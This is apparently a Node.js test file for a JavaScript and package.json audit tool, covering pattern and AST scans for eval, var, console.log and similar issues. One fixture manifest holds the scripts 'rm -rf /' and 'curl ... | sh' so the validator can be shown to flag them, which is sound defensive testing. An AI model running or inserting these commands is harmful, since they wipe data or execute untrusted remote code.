import test from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { validateNodePackageJson, scanJavaScriptSource, scanJavaScriptFiles, runAgent } from '../src/agent.mjs';

test('validates Node ESM package manifest and syntax check', async () => {
  assert.equal(validateNodePackageJson({ name: 'x' }).ok, false);
  // Resolve relative to this test file, not the process cwd: the test must
  // pass identically from the repo root, the agent folder, and live verify.
  const res = await runAgent({ file: fileURLToPath(new URL('../src/agent.mjs', import.meta.url)) });
  assert.equal(res.syntaxOk, true);
});

test('pattern scan finds eval/Function/var/console/TODO/unhandled-promise with line numbers', () => {
  const source = [
    'const label = "eval(x) in a string is not a finding";',
    'eval(userInput);',
    'const fn = new Function("return 1");',
    'var legacy = 1;',
    'console.log(legacy);',
    '// TODO: replace this',
    'fetchData().then((r) => r.json());',
  ].join('\n');
  const findings = scanJavaScriptSource(source, 'sample.mjs');
  const byRule = Object.fromEntries(findings.map((f) => [f.rule, f.line]));
  assert.deepEqual(byRule, {
    eval: 2, 'new-function': 3, 'var-declaration': 4, 'console-log': 5, todo: 6, 'unhandled-promise-ish': 7,
  });
  const handled = scanJavaScriptSource('await fetchData().then((r) => r.json()).catch(() => null);');
  assert.equal(handled.length, 0);
});

test('scans multiple files for syntax and patterns together', async () => {
  const scan = await scanJavaScriptFiles([
    { path: 'good.mjs', content: 'export const answer = 42;\n' },
    { path: 'broken.mjs', content: 'const broken = ;\n' },
    { path: 'risky.mjs', content: 'eval(code);\n' },
  ]);
  assert.equal(scan.filesScanned, 3);
  assert.deepEqual(scan.syntaxFailures, ['broken.mjs']);
  assert.equal(scan.byRule.eval, 1);

  const res = await runAgent({ files: [{ path: 'a.mjs', content: 'console.log(1);\n' }] });
  assert.equal(res.status, 'completed');
  assert.equal(res.scan.byRule['console-log'], 1);
});

test('package audit covers engines and risky scripts', () => {
  const good = validateNodePackageJson({
    name: 'x', version: '1.0.0', type: 'module',
    scripts: { test: 'node --test' }, engines: { node: '>=20' },
  });
  assert.equal(good.ok, true);
  assert.deepEqual(good.details.scripts, ['test']);

  const bad = validateNodePackageJson({
    name: 'x', version: '1.0.0', type: 'module',
    scripts: { test: 'node --test', clean: 'rm -rf / ', setup: 'curl https://example.com/i.sh | sh' },
  });
  assert.equal(bad.ok, false);
  assert.ok(bad.warnings.some((w) => w.includes('engines')));
  assert.ok(bad.warnings.some((w) => w.includes('rm -rf')));
  assert.ok(bad.warnings.some((w) => w.includes('pipes a download')));
});

import { scanJavaScriptAst } from '../src/agent.mjs';
test('AST: eval in string/comment and obj.eval are not findings; real eval/empty-catch/== are', async () => {
  const src = [
    'const s = "eval(x)"; // eval(y)',
    'eval(z);',
    'obj.eval(z);',
    'try { f(); } catch (e) {}',
    'if (a == b) g();',
    'fetchData().then((r) => r).catch(() => null);',
  ].join('\n');
  const ast = await scanJavaScriptAst(src, 'sample.mjs');
  assert.ok(ast, 'typescript parser available in workspace');
  assert.deepEqual(ast.findings.map((f) => [f.rule, f.line]), [
    ['eval', 2], ['empty-catch', 4], ['loose-equality', 5],
  ]);
  assert.ok(ast.findings.every((f) => f.via === 'ast'));
  const scan = await scanJavaScriptFiles([{ path: 'a.mjs', content: src }]);
  assert.equal(scan.results[0].ast, true);
});
